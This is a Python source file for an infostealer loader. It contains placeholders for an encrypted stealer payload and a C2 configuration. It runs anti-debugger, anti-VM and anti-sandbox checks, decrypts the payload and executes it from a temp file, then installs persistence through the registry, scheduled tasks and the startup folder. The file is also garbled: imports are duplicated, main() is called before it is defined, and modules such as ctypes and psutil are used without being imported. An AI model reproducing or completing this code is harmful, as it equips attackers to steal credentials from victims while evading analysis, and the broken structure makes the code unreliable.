import sys
import os
import base64
import json
import importlib.util
import tempfile
import threading
import time
from cryptography.fernet import Fernet
from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.primitives.kdf.pbkdf2 import PBKDF2HMAC

# ============================================================================
# EMBEDDED DATA (Set by build.py)
# ============================================================================

import sys
import os
import base64
import json
import importlib.util
import tempfile
import threading
import time
from cryptography.fernet import Fernet
from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.primitives.kdf.pbkdf2 import PBKDF2HMAC

FERNET_KEY_BASE64 = "BASE64_ENCODED_KEY_FROM_CONFIG_PY"
ENCRYPTED_PAYLOAD_B64 = """BASE64_ENCODED_ENCRYPTED_STEALER_PY"""
ENCRYPTED_CONFIG_B64 = """BASE64_ENCODED_CONFIG_ENCRYPTED"""

class AntiAnalysis:
    @staticmethod
    def run_checks():
        try:
            if ctypes.windll.kernel32.IsDebuggerPresent():
                sys.exit(0)
        except:
            pass
        vm_processes = ['vmtoolsd.exe', 'vmwaretray.exe', 'VBoxService.exe', 'VBoxTray.exe']
        try:
            for proc in psutil.process_iter(['name']):
                if proc.info['name'] and proc.info['name'].lower() in vm_processes:
                    sys.exit(0)
        except:
            pass
        try:
            if "SbieDll.dll" in str(ctypes.windll.kernel32.GetModuleHandleW(b"SbieDll.dll")):
                sys.exit(0)
        except:
            pass
        return True

def derive_key(password_b64: str, salt_b64: str) -> bytes:
    password = base64.b64decode(password_b64)
    salt = base64.b64decode(salt_b64)
    kdf = PBKDF2HMAC(
        algorithm=hashes.SHA256(),
        length=32,
        salt=salt,
        iterations=480000
    )
    key = base64.urlsafe_b64encode(kdf.derive(password))
    return key

class PayloadLoader:
    def __init__(self):
        self.fernet_key = None
        self.config = None
    def decrypt_config(self) -> dict:
        try:
            fernet_key = base64.b64decode(FERNET_KEY_BASE64)
            fernet = Fernet(fernet_key)
            encrypted_config = base64.b64decode(ENCRYPTED_CONFIG_B64)
            decrypted_config_json = fernet.decrypt(encrypted_config).decode('utf-8')
            config = json.loads(decrypted_config_json)
            self.fernet_key = derive_key(
                config['c2']['ENCRYPTION_PASSWORD'],
                config['salt']
            )
            self.config = config
            return config
        except Exception as e:
            sys.exit(0)
    def decrypt_payload(self) -> str:
        try:
            if not self.fernet_key:
                self.decrypt_config()
            payload_fernet = Fernet(self.fernet_key)
            encrypted_payload = base64.b64decode(ENCRYPTED_PAYLOAD_B64)
            decrypted_payload_code = payload_fernet.decrypt(encrypted_payload).decode('utf-8')
            return decrypted_payload_code
        except Exception as e:
            sys.exit(0)
    def execute_payload(self) -> None:
        try:
            payload_code = self.decrypt_payload()
            with tempfile.NamedTemporaryFile(mode='w', suffix='.py', delete=False) as tmp_file:
                tmp_file.write(payload_code)
                tmp_file_path = tmp_file.name
            spec = importlib.util.spec_from_file_location("stealer_module", tmp_file_path)
            stealer_module = importlib.util.module_from_spec(spec)
            spec.loader.exec_module(stealer_module)
            stealer_module.main_payload(self.fernet_key, self.config)
        except Exception as e:
            pass
        finally:
            try:
                if 'tmp_file_path' in locals() and os.path.exists(tmp_file_path):
                    os.remove(tmp_file_path)
            except:
                pass

class PersistenceManager:
    @staticmethod
    def establish():
        try:
            from persistence import PersistenceManager as Persist
            persister = Persist()
            persister.add_method(RegistryPersistence())
            persister.add_method(ScheduledTaskPersistence())
            persister.add_method(StartupFolderPersistence())
            persister.establish()
        except:
            pass


if __name__ == "__main__":
    main()
# MAIN
# ============================================================================

def main():
    """Main entry point."""
    
    # Run anti-analysis checks
    AntiAnalysis.run_checks()
    
    # Load and execute payload
    loader = PayloadLoader()
    loader.execute_payload()
    
    # Establish persistence (after successful first run)
    PersistenceManager.establish()


if __name__ == "__main__":
    main()
